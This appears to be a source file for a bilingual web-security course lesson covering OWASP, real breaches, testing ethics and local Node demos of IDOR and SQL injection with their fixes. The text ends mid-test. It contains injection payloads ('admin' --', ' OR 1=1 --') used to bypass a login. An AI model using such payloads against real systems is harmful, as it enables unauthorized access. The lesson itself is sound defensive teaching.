/**
 * web-security — Section 0 — Security as a developer skill / Mục 0 — Bảo mật là kỹ năng của lập trình viên
 * Soạn: Gemini 4 Neon (Antigravity) theo scratchpad agy-a-web-security/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200)
 * · soát kiến thức Claude Sonnet 5.5. Ghép bằng ghep.mjs 2026-11-29T11:25. GIỮ slug + title chương (seeder neo bằng chúng).
 */
export default {
  title: "Section 0 — Security as a developer skill|||Mục 0 — Bảo mật là kỹ năng của lập trình viên",
  description: "Tư duy bảo mật và phòng thí nghiệm an toàn để học.",
  lessons: [
    {
      title: "Start here (1/2) — What web security is, and why every developer owns it|||Bắt đầu tại đây (1/2) — Bảo mật web là gì, và vì sao lập trình viên nào cũng phải biết",
      slug: "sec-0-8-bat-dau-tai-day",
      type: "LESSON",
      isFreePreview: true,
      description: "Nhập môn bảo mật web từ con số 0 cho lập trình viên: hình ảnh đời thường, lịch sử OWASP Top 10, hai demo chạy thật trên máy, đạo đức kiểm thử, bản đồ khoá học và góc phỏng vấn.",
      content: `
<div class="ml-en">
<span class="eyebrow">Section 0 · Start here (1/2)</span>
<h2>Web security is not a hacker movie — it is everyday backend engineering</h2>
<p class="lead">Welcome. Maybe you have already built a working Express API, a Next.js site, or a Spring Boot project for a university class. Login works, HTTPS has a green padlock, and the admin button is hidden from regular users — so it feels "safe enough". In the next twenty-five minutes, you will see why most web breaches happen inside ordinary application code, how OWASP and the Top 10 came to exist, how to trigger and fix two real vulnerabilities on your own laptop, what ethical rules govern every lab in this course, and what companies and interviewers actually expect from a developer.</p>
<p>This lesson and <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Start here (2/2)</a> form the front door of the course. Here you build the mental model, run your first local break-and-fix demos, and pick your course-long project. The next lesson walks through famous real breaches (including Equifax 2017 and leaked keys on GitHub), common student mistakes, and a clear study roadmap. After that, <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Lesson 0.1</a> launches a deliberately vulnerable app inside Docker on your own machine, <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Lesson 0.2</a> teaches you to spot risks in twenty minutes before writing code, <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a> wraps up Section 0 with Project Milestone 0 (submitting your chosen topic), and <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Quiz 0.4</a> checks your understanding with 8 scenario questions.</p>

<h3>What web security is — an everyday picture first</h3>
<p>Forget hoodies and green scrolling text. Picture a modern apartment building with five layers of protection. Having a strong front gate does not stop a resident from opening a neighbour's unlocked door, and having locks on every door does not help if someone taped the master key under the welcome mat.</p>
<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-8-bat-dau-tai-day-a1.webp" alt="Illustration of a multi-layer building showing five security zones: lobby badge check, room locks, envelope inspection desk, locked vault, and security camera."></p>
<p>Every part of that building maps straight to a layer of web security you build in code: the <strong>lobby turnstile</strong> checks who you are (<em>authentication</em>), the <strong>individual apartment locks</strong> check which room belongs to you (<em>authorization</em>), the <strong>reception desk inspecting incoming envelopes</strong> prevents forged instructions from slipping inside (<em>input validation and safe parsing</em>), the <strong>locked steel vault</strong> keeps passwords and API keys unreadable even if someone peeks inside (<em>hashing and secret management</em>), and the <strong>security camera plus alarm</strong> tells you when someone tries to pick a lock at 3 a.m. (<em>logging and monitoring</em>).</p>
<div class="kv-grid">
  <div class="kv"><span class="k">Broken Access Control (IDOR)</span><span class="v">A hotel receptionist verifies that you are a guest staying at the hotel, then hands you the key to Room 405 just because you asked for "405" — without checking whether Room 405 is actually registered under your name.</span></div>
  <div class="kv"><span class="k">SQL Injection</span><span class="v">Writing an extra command inside a paper bank form — "Account: admin; ignore the signature check below" — and a literal-minded clerk obeys the handwritten sentence as an official instruction.</span></div>
  <div class="kv"><span class="k">Cross-Site Scripting (XSS)</span><span class="v">Someone pins a forged instruction card onto a shared classroom noticeboard. The next student who reads the board automatically follows the hidden order and hands over their ID badge.</span></div>
  <div class="kv"><span class="k">Leaked Secrets</span><span class="v">Writing your bank card PIN on a sticky note glued to the card, then posting a photo of it in a public group chat — and thinking deleting the message five minutes later makes the PIN safe again.</span></div>
</div>
<p>Put simply, <strong>web security</strong> is the engineering discipline of keeping a web application, its APIs, and its users' data safe against deliberate misuse — not only against accidental bugs. Functional testing asks: <em>"Does the feature work when a polite user clicks the right buttons?"</em> Security thinking asks: <em>"What happens when someone ignores my UI, sends malformed input, swaps an ID, replays an old token, or calls an endpoint out of order?"</em></p>
<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Layer 1 · Browser &amp; Client</span><span class="lz-v">HTML, React/Next.js, cookies, and browser policies — <strong>CSP</strong> (rules restricting which scripts may run, Chapter 2), <strong>SameSite</strong> (rules controlling when cookies are sent across sites, Chapter 5), and <strong>CORS</strong> (rules on which external origins may read API responses, Chapter 5). Protects users from scripts stealing their session, but the server must never trust client-side checks alone.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 2 · Transport &amp; Reverse Proxy</span><span class="lz-v">HTTPS/TLS encrypts traffic in flight; Nginx or a gateway enforces rate limits, body-size caps, and security headers. It stops eavesdroppers on public Wi-Fi, not buggy backend logic.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 3 · Application &amp; API Code</span><span class="lz-v">Express, Next.js Route Handlers, or Spring Boot controllers. Where most high-impact bugs live: access control checks, parameterized queries, upload rules, and session revocation.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 4 · Database, Files &amp; Secrets</span><span class="lz-v">PostgreSQL least-privilege accounts, salted password hashes (bcrypt/argon2, Chapter 4), safe object storage (R2/S3, Chapter 6), and runtime environment secrets kept completely out of Git and Docker layers (Chapter 7).</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 5 · Logs, Alerts &amp; Backups</span><span class="lz-v">Structured audit logs (without passwords or tokens), spikes in 401/403 detection, incident response playbooks, and offline-tested backups so a breach is noticed and recoverable (Chapter 9).</span></div>
</div>
<p>Before diving into real bugs, learn two compact vocabulary sets that show up in almost every security discussion and developer interview — mapped straight onto a lab-booking API (<code>GET /api/bookings/:id</code>) where user <code>an</code> tries to peek at <code>binh</code>'s booking <code>102</code>:</p>
<ul>
  <li><strong>The CIA Triad (three properties we protect):</strong> <strong>Confidentiality</strong> keeps private data readable only by authorized users (broken when <code>an</code> reads <code>binh</code>'s private booking <code>102</code>); <strong>Integrity</strong> prevents unauthorized edits or deletions (broken if <code>an</code> can modify or cancel <code>binh</code>'s booking); <strong>Availability</strong> ensures legitimate users can still reach the app when needed (broken if an attacker floods or crashes the API).</li>
  <li><strong>Vulnerability</strong> (the flaw in code or config): the API forgets to check <code>booking.ownerId === userId</code>.</li>
  <li><strong>Threat</strong> (who or what could abuse it): another logged-in student or an automated script scanning sequential IDs.</li>
  <li><strong>Exploit</strong> (the concrete action triggering the flaw): <code>an</code> swapping <code>/api/bookings/101</code> to <code>/api/bookings/102</code>.</li>
  <li><strong>Risk</strong> (likelihood × impact): exposing private student notes, secret codes, and breaching trust or privacy rules.</li>
</ul>
<p>Now play "what if?" with three situations every student team runs into:</p>
<ul>
  <li><strong>What if</strong> your SWP391 team builds <code>GET /api/orders/:id</code>, checks that the caller is logged in, and forgets to verify that the order belongs to that user? Any student with an account can write a five-line loop from <code>id=1</code> to <code>id=5000</code> and download every customer's order, phone number, and address in seconds.</li>
  <li><strong>What if</strong> you prefix a paid third-party API key with <code>NEXT_PUBLIC_</code> in Next.js so a frontend component can call it directly? Next.js bakes that variable into the public JavaScript bundle shipped to every browser. Anyone opening DevTools can copy your key and burn through your quota or bill.</li>
  <li><strong>What if</strong> a user changes their password after suspecting their laptop was compromised, yet your API never checks whether their old <strong>JWT</strong> (JSON Web Token — a signed login pass issued by the server, covered in Chapter 4) was issued <em>before</em> the password change? The attacker keeps calling your API undisturbed for days or weeks.</li>
</ul>

<h3>Why every developer owns security — and stories from a real student project</h3>
<p>A common myth is that security belongs to a separate "cybersecurity team" or to the firewall sitting in front of the server. In reality, a network firewall does not understand your application's business rules, and even when a <strong>WAF</strong> (Web Application Firewall) or reverse proxy terminates TLS and reads the HTTP request body, it still cannot know who owns booking <code>102</code>. A legitimate request to view your own booking and a malicious request to read someone else's booking look structurally identical at the gateway — only <strong>your application code</strong> knows who owns row <code>102</code>.</p>
<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-8-bat-dau-tai-day-a2.webp" alt="Illustration of a trust boundary wall separating untrusted incoming requests from browsers and bots on the left from the backend server and database on the right via a filtering shield gate."></p>
<p>The single most useful habit in web security is drawing a <strong>trust boundary</strong> in your head. Everything crossing from the left side of that wall — URL parameters, query strings, JSON request bodies, cookies, HTTP headers, filenames, <code>Content-Type</code> headers — comes from an <strong>untrusted source</strong>. Attackers do not have to click buttons in your React frontend; they can run <code>curl</code>, open the browser console, or write a script to send any payload they want directly to your API.</p>
<div class="note-ct"><strong>Real incidents from a live student production project (anonymised from an internal incident log):</strong>
<ul>
  <li><strong>Incident A (15/11/2026 — password change did not log out other devices):</strong> Whenever a user changed or reset their password (or an admin changed their role), the backend properly incremented a <code>roleVersion</code> counter in the database (<code>roleVersion</code> is a permission/session version number stored both in the database and inside each issued JWT: when a password or role changes, the database counter goes up so any old token carrying the older number must be rejected). However, the REST authentication middleware (<code>authenticate</code>, admin guard, and <code>refreshToken</code>) only checked whether the account was enabled and never compared the JWT's <code>roleVersion</code> against the database. An attacker holding a stolen token could keep calling APIs and refreshing tokens for up to 30 days even after a password change. <em>Fix:</em> enforce a shared session-validity check returning <code>401 SESSION_REVOKED</code> on every REST and refresh path, add <code>POST /auth/logout-all</code>, and add real database tests proving old tokens fail.</li>
  <li><strong>Incident B (14/11/2026 — presigned file upload trusted client-supplied type and key):</strong> Two <strong>presigned upload</strong> routes (routes that issue a short-lived, server-signed URL allowing a browser to upload a file directly to cloud object storage without sending the file bytes through the API server) signed whatever <code>Content-Type</code> the client claimed — allowing active files such as HTML, SVG, or JavaScript to be uploaded into the shared media bucket. Meanwhile, the <strong>upload-completion endpoint</strong> (the follow-up API the frontend calls once the upload finishes so the server records the stored file key) checked only a filename regex without verifying that the object key belonged to the caller — letting a user <strong>enqueue another user's object for cleanup</strong> (place someone else's storage key into a queue that a background cleanup job later deletes when expired). <em>Fix:</em> downgrade dangerous active types (HTML/SVG/JS/XML by type or extension) to <code>application/octet-stream</code> before signing, verify key ownership (<code>403 KEY_NOT_OWNED</code>) in completion and cleanup jobs, and verify with automated permission tests.</li>
</ul>
<p>Notice what both bugs have in common: neither was caused by a broken firewall or a zero-day Linux kernel flaw. Both were ordinary backend logic omissions — and both were caught and fixed by reading code critically and writing tests.</p></div>

<div class="pitfall co-tieu-de"><p><strong>Trap — "My app uses HTTPS, requires JWT login, and the React UI hides the Delete button from normal users, so it is secure."</strong> None of those three stops a broken backend endpoint. HTTPS only encrypts traffic in transit between the client and your server — the request still reaches your API (and even when a WAF decrypts and inspects the request, it does not know whether post <code>42</code> or booking <code>102</code> belongs to the caller). A valid JWT only proves who the caller is (that they hold a valid account), not that they own the record being requested. Hiding a button in React only changes pixels in the browser — anyone can open DevTools, read the API URL, and send <code>DELETE /api/posts/42</code> with their own valid token. Every security decision must be enforced on the server.</p></div>

<h3>How OWASP and the Top 10 were born — history and how to read them</h3>
<p>In the late 1990s and early 2000s, the web shifted from static brochure pages to interactive e-commerce stores, banking portals, and forums. Companies bought expensive network firewalls, yet kept getting breached through port 80 and port 443 because the vulnerabilities lived inside their own web code. Developers had no shared vocabulary for these bugs, and most security advice was locked inside expensive consulting reports.</p>
<p>In <strong>2001</strong>, Mark Curphey started <strong>OWASP</strong> — originally the <em>Open Web Application Security Project</em> — as an open, community-driven effort to publish free documentation, tools, and standards for application security. In <strong>2004</strong>, OWASP was incorporated as a U.S. 501(c)(3) non-profit foundation. In <strong>2023</strong>, the organization formally expanded the "W" in its name to the <strong>Open Worldwide Application Security Project</strong> to reflect that modern application security covers APIs, mobile apps, cloud workloads, and AI alongside traditional web apps.</p>
<p>OWASP's most famous document is the <strong>OWASP Top 10</strong> — an awareness list of the ten most critical web application security risks, updated every few years as the web evolves:</p>
<ul>
  <li><strong>2003 &amp; 2004</strong> — the first editions introduced developers worldwide to Injection, Cross-Site Scripting, Broken Access Control, and Broken Authentication as standard names.</li>
  <li><strong>2007, 2010 &amp; 2013</strong> — adopted widely by enterprises, auditors, and compliance standards as the baseline checklist for web applications.</li>
  <li><strong>2017</strong> — added XML External Entities (XXE) and Insecure Deserialization, while Injection remained #1.</li>
  <li><strong>2021</strong> — a major data-driven refresh: <strong>Broken Access Control climbed from #5 to #1</strong>, XSS merged into Injection (#3), Insecure Design (#4) highlighted architecture-level mistakes, and <strong>Server-Side Request Forgery (SSRF</strong> — tricking the server into calling an internal address on the attacker's behalf; Chapter 6) entered at #10 from community survey data.</li>
  <li><strong>2025 (latest edition)</strong> — updated for modern software risks: <strong>Broken Access Control stays #1</strong> and now <strong>absorbs SSRF</strong> (which is no longer a separate A10 item); <strong>Security Misconfiguration</strong> rises to #2; <strong>Software Supply Chain Failures</strong> (#3) expands 2021's Vulnerable &amp; Outdated Components into a dedicated supply-chain category; and <strong>Mishandling of Exceptional Conditions</strong> enters as the new #10 (covering insecure error states and fail-open behavior). Alongside the web Top 10, OWASP publishes the <strong>OWASP API Security Top 10</strong> (2019 and 2023 editions), where Broken Object Level Authorization (BOLA/IDOR) sits at #1.</li>
</ul>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1 · Real data + survey</span><span class="lz-t">Collect evidence across organizations</span><span class="lz-d">OWASP gathers anonymized vulnerability counts from real security assessments, plus a community survey for high-impact risks that automated scanners often miss (such as SSRF).</span></div>
  <div class="lz-step"><span class="lz-k">Step 2 · Map to CWE</span><span class="lz-t">Group weaknesses cleanly</span><span class="lz-d">Individual bug reports are mapped to MITRE <strong>CWE</strong> (Common Weakness Enumeration — a standardized catalog indexing software weakness root causes, such as CWE-89 for SQL injection) so hundreds of bugs roll up into clear risk categories.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3 · Rank Top 10</span><span class="lz-t">Publish the awareness list</span><span class="lz-d">Categories are ranked by prevalence and exploitability/impact. It is an awareness starting point, not an exhaustive compliance checklist.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4 · Engineer fixes</span><span class="lz-t">Use Cheat Sheets &amp; ASVS</span><span class="lz-d">Developers pair the Top 10 with the OWASP Cheat Sheet Series and <strong>ASVS</strong> (Application Security Verification Standard — OWASP's detailed, testable checklist of web security requirements) to implement concrete defenses and tests.</span></div>
</div>
<p>The latest edition is <strong>OWASP Top 10:2025</strong>; the table below uses the <strong>2021 framework</strong> solely to map cleanly onto how chapters are organized in this course (with key 2025 updates noted):</p>
<table>
  <thead>
    <tr><th>OWASP Top 10 (2021 course map)</th><th>What it means in plain language</th><th>Where you master it here</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>A01 · Broken Access Control</strong></td><td>Users read or modify records or admin actions they do not own (remains A01 in 2025 and now includes SSRF)</td><td>Chapter 3 (IDOR, RBAC — role-based access control, mass assignment, authz tests)</td></tr>
    <tr><td><strong>A02 · Cryptographic Failures</strong></td><td>Weak password storage, missing HTTPS, exposed secrets or sensitive data (A04 in 2025)</td><td>Chapter 4 (bcrypt/argon2) &amp; Chapter 7 (secrets)</td></tr>
    <tr><td><strong>A03 · Injection</strong></td><td>Untrusted input alters SQL, NoSQL, shell commands, or browser HTML/JS (XSS) (A05 in 2025)</td><td>Chapter 1 (SQL/NoSQL/Command) &amp; Chapter 2 (XSS)</td></tr>
    <tr><td><strong>A04 · Insecure Design</strong></td><td>Missing security controls in the feature design itself, before code is written (A06 in 2025)</td><td>Lesson 0.2 (Threat modelling) &amp; Chapter 10</td></tr>
    <tr><td><strong>A05 · Security Misconfiguration</strong></td><td>Open CORS, missing security headers, exposed debug pages or default creds (rises to A02 in 2025)</td><td>Chapter 5 (CORS/headers) &amp; Chapter 7</td></tr>
    <tr><td><strong>A06 · Vulnerable &amp; Outdated Components</strong></td><td>Shipping libraries with known CVEs or malicious npm packages (expanded into A03:2025 Software Supply Chain Failures)</td><td>Chapter 8 (npm audit, Dependabot, supply chain)</td></tr>
    <tr><td><strong>A07 · Identification &amp; Auth Failures</strong></td><td>Weak login rate limits, unsafe cookies/JWTs, sessions not revoked (A07:2025 Authentication Failures)</td><td>Chapter 4 (passwords, sessions, JWT, MFA)</td></tr>
    <tr><td><strong>A08 · Software &amp; Data Integrity Failures</strong></td><td>Unsafe deserialization, unsigned updates, compromised CI or packages (remains A08 in 2025)</td><td>Chapter 6 (parsing) &amp; Chapter 8 (lockfiles/<strong>SBOM</strong> — Software Bill of Materials, an inventory of every library your app ships)</td></tr>
    <tr><td><strong>A09 · Security Logging &amp; Monitoring Failures</strong></td><td>Not logging attacks (or logging secrets), noticing breaches months too late (A09:2025 Security Logging &amp; Alerting Failures)</td><td>Chapter 9 (safe logs, detection, incident response)</td></tr>
    <tr><td><strong>A10 (2021) · Server-Side Request Forgery (SSRF)</strong></td><td>Tricking your server into fetching internal network or cloud metadata URLs (<em>merged into A01 in 2025 — no longer A10</em>)</td><td>Chapter 6 (SSRF &amp; allowlists)</td></tr>
  </tbody>
</table>
<div class="callout warn"><strong>Note for interviews (2021 vs. 2025):</strong> The table above uses the 2021 numbering solely to map onto this course's chapter layout. The current official edition is <strong>OWASP Top 10:2025</strong> (<code>owasp.org/Top10/2025</code>): A01 Broken Access Control (now absorbing SSRF), A02 Security Misconfiguration, A03 Software Supply Chain Failures, A04 Cryptographic Failures, A05 Injection, A06 Insecure Design, A07 Authentication Failures, A08 Software or Data Integrity Failures, A09 Security Logging &amp; Alerting Failures, and A10 <strong>Mishandling of Exceptional Conditions</strong>. Do not cite "A10 = SSRF" as current fact in interviews.</div>

<h3>The attacker's angle: real web breaches (and how to prevent them)</h3>
<p>Web vulnerabilities are not academic puzzles. Attackers run automated scanners across the entire internet every minute looking for well-known mistakes. Two documented incidents show how a single application-layer bug turns into a headline disaster:</p>
<ul>
  <li><strong>MOVEit Transfer (2023) — CVE-2023-34362 (sources: NVD, CISA):</strong> Progress Software's MOVEit Transfer managed file-transfer web application contained a critical <strong>SQL injection</strong> flaw. The Cl0p ransomware group exploited it at scale before patches were widely deployed, stealing sensitive data from thousands of organizations worldwide. <em>How to prevent it:</em> never concatenate untrusted input into SQL strings; always use parameterized queries (prepared statements) or safe ORM query builders, and limit database account privileges. You will dissect and patch SQL injection end to end in <a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Lesson 1.1</a>.</li>
  <li><strong>Capital One (2019) (sources: U.S. Department of Justice, Capital One public disclosure):</strong> A misconfigured web application firewall allowed an attacker to perform <strong>Server-Side Request Forgery (SSRF</strong> — tricking the server into calling an internal address on the attacker's behalf), making an EC2 server call the AWS <strong>instance metadata endpoint</strong> (<code>169.254.169.254</code> — an internal cloud-only address where a virtual machine fetches its own configuration and temporary keys) and return temporary <strong>IAM</strong> credentials (Identity and Access Management — AWS cloud permission keys). Those credentials were used to copy records of over 100 million credit card applicants and customers from S3 storage. <em>How to prevent it:</em> never let user input drive arbitrary outbound server requests, enforce strict URL allowlists, apply least-privilege IAM roles, and require IMDSv2 (AWS's hardened metadata protocol requiring a session token, covered in Chapter 6) on cloud instances. You will practice SSRF defenses in <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a>.</li>
</ul>
<p>In <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Start here (2/2)</a>, we continue with Equifax (2017, CVE-2017-5638) and real stories of API keys scraped from public GitHub repositories within minutes of a push.</p>

<h3>Ethics and the legal boundary: only test systems you own</h3>
<p>Before you run a single security demo in this course, burn this rule into memory: <strong>you may only test vulnerabilities on systems you own locally (<code>127.0.0.1</code> / <code>localhost</code>), on authorized training platforms, or on systems for which you hold explicit written authorization.</strong></p>
<p>Legitimate security testing happens only in these four contexts:</p>
<ol>
  <li><strong>Your own local environment:</strong> demo scripts, Docker containers (such as OWASP Juice Shop in Lesson 0.1), or a personal server you control.</li>
  <li><strong>Authorized training platforms and CTF challenges:</strong> intentionally vulnerable labs and Capture The Flag environments hosted specifically for practice (such as PortSwigger Web Security Academy or Hack The Box), strictly within the rules and lab instances provided.</li>
  <li><strong>An official Bug Bounty program:</strong> testing strictly within the documented scope and rules published by the company.</li>
  <li><strong>A signed penetration-testing contract:</strong> professional engagements with written authorization, target IP ranges, and emergency contacts.</li>
</ol>
<div class="pitfall co-tieu-de"><p><strong>Trap — "I just typed <code>' OR 1=1 --</code> into my university portal or an online shop to see if it was vulnerable; I did not steal anything, so it is harmless."</strong> Unauthorized probing is illegal in almost every jurisdiction (including Vietnam's Law on Cybersecurity and Criminal Code provisions on unauthorized access to computer networks, and the U.S. Computer Fraud and Abuse Act). Every request leaves your IP address and account ID in server logs, and a careless test payload can corrupt live data or trigger security lockouts. This course trains you to <em>build and defend</em>; keep every exploit strictly inside <code>127.0.0.1</code>.</p></div>

<h3>Hands-on step by step: see two bugs, fix them, and lock them with a test</h3>
<p>Theory sticks the moment you watch a bug fail and a fix block it on your own screen. All three scripts below run on <strong>Node.js 22.13+ (latest LTS recommended)</strong> on Mac, Windows, or Linux with <strong>zero external packages</strong> — no <code>npm install</code>, no network access, everything local inside your machine. (Note: on Node.js 22.5–22.12, Demo 2 requires <code>node --experimental-sqlite 02-sqli-xem-truoc.mjs</code>; from 22.13 onward no flag is needed, and seeing an <code>ExperimentalWarning</code> line about SQLite in stderr is completely normal.)</p>

<h4>Step 1 — See OWASP #1 (Broken Access Control / IDOR) and fix it in 3 lines</h4>
<p>Save this file as <code>01-idor-nhin-len.mjs</code> and run <code>node 01-idor-nhin-len.mjs</code>. It uses Node's built-in Web Standard <code>Request</code> and <code>Response</code> objects (the exact same model used by Next.js Route Handlers) to simulate a lab-booking API. User <code>an</code> is logged in legitimately, requests booking <code>101</code> (theirs), then swaps the URL to <code>102</code> (belonging to <code>binh</code>):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 1: Broken Access Control (IDOR) — seen locally, then fixed.</span>
<span class="tok-comment">// Uses Web Standard Request/Response built into Node 22.13+ (same model as Next.js Route Handlers).</span>

const bookings = new Map([
  ['101', { id: '101', ownerId: 'an', room: 'Lab 302', note: 'SWP391 demo rehearsal' }],
  ['102', { id: '102', ownerId: 'binh', room: 'Lab 405', note: 'Private thesis defense prep (secret code: 8842)' }],
]);

export function handleBookingRequest(req, { checkOwner }) {
  const userId = req.headers.get('x-user-id');
  if (!userId) {
    return Response.json({ error: 'UNAUTHENTICATED' }, { status: 401 });
  }

  const url = new URL(req.url);
  const match = url.pathname.match(/^&#92;/api&#92;/bookings&#92;/(&#92;d+)$/);
  if (!match) {
    return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
  }

  const booking = bookings.get(match[1]);
  if (!booking) {
    return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
  }

  <span class="tok-comment">// The missing 3-line check that turns an authenticated API into an IDOR leak:</span>
  if (checkOwner &amp;&amp; booking.ownerId !== userId) {
    return Response.json({ error: 'FORBIDDEN_NOT_OWNER' }, { status: 403 });
  }

  return Response.json(booking, { status: 200 });
}

async function runScenario(label, checkOwner) {
  console.log(&#96;=== &#36;{label} ===&#96;);
  for (const id of ['101', '102']) {
    const req = new Request(&#96;http://127.0.0.1:18501/api/bookings/&#36;{id}&#96;, {
      headers: { 'x-user-id': 'an' },
    });
    const res = handleBookingRequest(req, { checkOwner });
    console.log(&#96;an -&gt; GET /api/bookings/&#36;{id} =&gt; &#36;{res.status} &#36;{await res.text()}&#96;);
  }
}

await runScenario('BEFORE FIX (missing ownership check)', false);
await runScenario('AFTER FIX (ownership check enforced)', true);</code></pre>
<div class="out">=== BEFORE FIX (missing ownership check) ===
an -&gt; GET /api/bookings/101 =&gt; 200 {"id":"101","ownerId":"an","room":"Lab 302","note":"SWP391 demo rehearsal"}
an -&gt; GET /api/bookings/102 =&gt; 200 {"id":"102","ownerId":"binh","room":"Lab 405","note":"Private thesis defense prep (secret code: 8842)"}
=== AFTER FIX (ownership check enforced) ===
an -&gt; GET /api/bookings/101 =&gt; 200 {"id":"101","ownerId":"an","room":"Lab 302","note":"SWP391 demo rehearsal"}
an -&gt; GET /api/bookings/102 =&gt; 403 {"error":"FORBIDDEN_NOT_OWNER"}</div>
<p>Look closely at the two blocks of output. Before the fix, <code>an</code> was authenticated (<code>x-user-id: an</code> was present), yet changing one digit from <code>101</code> to <code>102</code> returned <code>200</code> along with <code>binh</code>'s private note and secret code. Adding three lines — checking <code>booking.ownerId !== userId</code> — turned the leak into <code>403 FORBIDDEN_NOT_OWNER</code> while leaving <code>an</code>'s own booking working normally. Note that the <code>checkOwner</code> flag in this script is only a teaching switch so one file can demonstrate both "before fix" (<code>false</code>) and "after fix" (<code>true</code>); in real application code you remove that flag completely and always write <code>if (booking.ownerId !== userId)</code> unconditionally (as shown in Step 3 below). (In real apps, <code>userId</code> also comes from a verified session or signed JWT, never from a raw client header — Chapter 3 and Chapter 4 cover the full production pattern.)</p>
<p><strong>403 vs. 404 (a classic interview question):</strong> Returning <code>403 FORBIDDEN_NOT_OWNER</code> stops the data leak, yet still reveals that booking <code>102</code> <em>exists</em> (allowing an attacker to enumerate valid IDs). Many production systems — such as GitHub for private repositories — intentionally return <code>404 NOT_FOUND</code> for records owned by someone else so callers cannot tell "does not exist" apart from "not yours"; this lesson chooses <code>403</code> deliberately so you can clearly distinguish a blocked ownership check from a missing route while learning.</p>

<h4>Step 2 — Preview SQL Injection in an in-memory SQLite database</h4>
<p>Now let's bring the "handwritten command on a bank form" analogy to life using Node's built-in <code>node:sqlite</code> module (no database server installation required; works without flags on Node.js 22.13+ — an <code>ExperimentalWarning</code> line on stderr is normal; on 22.5–22.12 pass <code>--experimental-sqlite</code>). Save as <code>02-sqli-xem-truoc.mjs</code> and run <code>node 02-sqli-xem-truoc.mjs</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 2: Preview of SQL injection using built-in node:sqlite (in-memory DB)</span>
import { DatabaseSync } from 'node:sqlite';

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT, password TEXT, role TEXT);
  INSERT INTO users (username, password, role) VALUES
    ('admin', 'Sup3rS3cret!99', 'ADMIN'),
    ('an', 'an-pass-2026', 'STUDENT');
&#96;);

<span class="tok-comment">// VULNERABLE: concatenates user input directly into SQL command</span>
function loginUnsafe(username, password) {
  const sql = &#96;SELECT id, username, role FROM users WHERE username = '&#36;{username}' AND password = '&#36;{password}'&#96;;
  return { sql, user: db.prepare(sql).get() ?? null };
}

<span class="tok-comment">// SAFE: separates SQL structure from data with ? placeholders</span>
function loginSafe(username, password) {
  const sql = 'SELECT id, username, role FROM users WHERE username = ? AND password = ?';
  return { sql, user: db.prepare(sql).get(username, password) ?? null };
}

const payloadUser = "admin' --";
const wrongPass = 'anything';

console.log('=== UNSAFE LOGIN (string concatenation) ===');
const r1 = loginUnsafe(payloadUser, wrongPass);
console.log('SQL executed:', r1.sql);
console.log('Result:', JSON.stringify(r1.user));

console.log('=== SAFE LOGIN (parameterized query) ===');
const r2 = loginSafe(payloadUser, wrongPass);
console.log('SQL template:', r2.sql);
console.log('Result with attack payload:', JSON.stringify(r2.user));
const r3 = loginSafe('an', 'an-pass-2026');
console.log('Result with valid student:', JSON.stringify(r3.user));
db.close();</code></pre>
<div class="out">=== UNSAFE LOGIN (string concatenation) ===
SQL executed: SELECT id, username, role FROM users WHERE username = 'admin' --' AND password = 'anything'
Result: {"id":1,"username":"admin","role":"ADMIN"}
=== SAFE LOGIN (parameterized query) ===
SQL template: SELECT id, username, role FROM users WHERE username = ? AND password = ?
Result with attack payload: null
Result with valid student: {"id":2,"username":"an","role":"STUDENT"}</div>
<p>Read the <code>SQL executed</code> line. The attacker typed <code>admin' --</code> into the username field. The single quote closed the SQL string early, and <code>--</code> turned the entire <code>AND password = 'anything'</code> check into a SQL comment! The database dutifully returned the <code>ADMIN</code> account without ever checking the password. In <code>loginSafe</code>, the <code>?</code> placeholders tell SQLite to compile the SQL structure <em>first</em> and bind the user input purely as text data — so SQLite looks for a user literally named <code>admin' --</code>, finds nobody (<code>null</code>), and valid logins still succeed. (Note: real apps also never store plaintext passwords; Chapter 4 teaches salted hashing with bcrypt/argon2, and <a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Lesson 1.1</a> covers SQL injection deeply with PostgreSQL and Prisma.)</p>

<h4>Step 3 — Lock the fix with a regression test so it never returns</h4>
<p>Fixing a bug once is not enough: two months later a teammate refactoring the route might accidentally remove the ownership check. Save as <code>03-regression-test.mjs</code> and run <code>node --test --test-reporter=spec 03-regression-test.mjs</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 3: Security regression test using built-in node:test + node:assert</span>
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';

const bookings = new Map([
  ['101', { id: '101', ownerId: 'an', room: 'Lab 302' }],
  ['102', { id: '102', ownerId: 'binh', room: 'Lab 405' }],
]);

function handleBookingRequest(req) {
  const userId = req.headers.get('x-user-id');
  if (!userId) return Response.json({ error: 'UNAUTHENTICATED' }, { status: 401 });

  const id = new URL(req.url).pathname.split('/').pop();
  const booking = bookings.get(id);
  if (!booking) return Response.json({ error: 'NOT_FOUND' }, { status: 404 });

  if (booking.ownerId !== userId) {
    return Response.json({ error: 'FORBIDDEN_NOT_OWNER' }, { status: 403 });
  }
  return Response.json(booking, { status: 200 });
}

describe('Booking API access control', () =&gt; {
  it('blocks anonymous requests with 401', () =&gt; {
